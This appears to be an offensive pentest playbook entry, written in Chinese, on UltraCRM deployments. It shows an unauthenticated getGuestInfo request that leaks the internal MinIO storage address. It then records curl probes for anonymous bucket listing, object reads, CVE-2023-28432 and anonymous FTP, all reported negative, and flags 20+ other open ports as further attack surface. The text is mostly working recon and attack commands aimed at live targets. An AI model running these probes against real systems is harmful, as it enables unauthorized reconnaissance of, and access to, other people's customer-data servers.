# UltraCRM 第二实例 getGuestInfo 泄露 DFS 直连地址 + MinIO DFS 匿名访问面排查（阴性）

## 前置条件
- 目标公网可达；DFS 直连时注意：经代理会 TLS 断连，用 `curl --noproxy '*'` 直连。
- 同栈参考：已有条目 `ultracrm-tonethink-公网暴露-getguestinfo-配置泄露-登录协议base65还原`（另一实例，含 loginAuth 协议还原）。

## 1. 指纹确认
```
curl -s http://<TARGET>:8080/ | grep -i title
# <title>UltraCRM by ToneThink.Soft</title>
```

## 2. 非预期泄露 DFS 后端直连地址（本条核心）
```
curl -X POST http://<TARGET>:8080/webcall/chat/guest/getGuestInfo \
  -H 'Content-Type: application/json' -d '{}'
```
判据（成立）：HTTP 200，`data` 为 JSON 字符串，内含：
```json
{"msg":"OK","code":200,"data":"{\"mci_ip\":\"127.0.0.1\",\"dfs_url_ex\":\"http://<DFS_IP>:9000\",\"dfs_url\":\"http://<DFS_IP>:9000\"}"}
```
→ 拿到 DFS（MinIO）直连地址。本例同时确认另一路 `https://<同栈域名>:19000`（经 nginx 的 DFS 入口）。

## 3. MinIO DFS 匿名访问面排查（本例全部阴性，勿再重复走）
对 `<DFS_IP>:9000`（直连）与 `<同栈域名>:19000`（nginx）逐一验证：
```
curl --noproxy '*' -s http://<DFS_IP>:9000/            # → S3 AccessDenied (403)
curl --noproxy '*' -s 'http://<DFS_IP>:9000/?list-type=2'  # → AccessDenied
curl --noproxy '*' -s http://<DFS_IP>:9000/group1/      # → AccessDenied
curl --noproxy '*' -s http://<DFS_IP>:9000/<任意对象路径>  # → AccessDenied
curl --noproxy '*' -s -X POST http://<DFS_IP>:9000/minio/bootstrap/v1/verify -d '{}'
# → XMinioUnknownAPIRequest → CVE-2023-28432（环境变量泄露）不适用
curl --noproxy '*' -s http://<DFS_IP>:9000/minio/health/live  # 200 仅健康探针，无数据
# FTP:
curl --noproxy '*' -s ftp://<DFS_IP>/ --user anonymous:anonymous
# → vsFTPd 3.0.3, "530 Login incorrect"（匿名拒绝）
```
**结论**：两个 MinIO 均无匿名读面；触达用户数据文件必须先拿到 MinIO access key/secret 或 CRM 座席会话。别再对同栈 MinIO 盲测匿名/列桶/CVE-2023-28432/FTP。

## 4. 同主机其他暴露面（顺带测绘）
全端口扫描另见：Tomcat/8.5.32(:808)、UltraAudio 平台管理(:6062, Layui 登录页) 等 20+ 开放端口，可纳入后续攻击面。

## 失败常见原因
- 请求挂代理后连接被断：该栈对代理 TLS 不友好，务必 `--noproxy '*'` 直连。
- getGuestInfo 返回非 200 / data 为空：实例路由不同，先确认 `/` 的 UltraCRM title 再打接口。
- 把 `?list-type=2` AccessDenied 当作"bucket 不存在"：是策略封死，不是路径问题。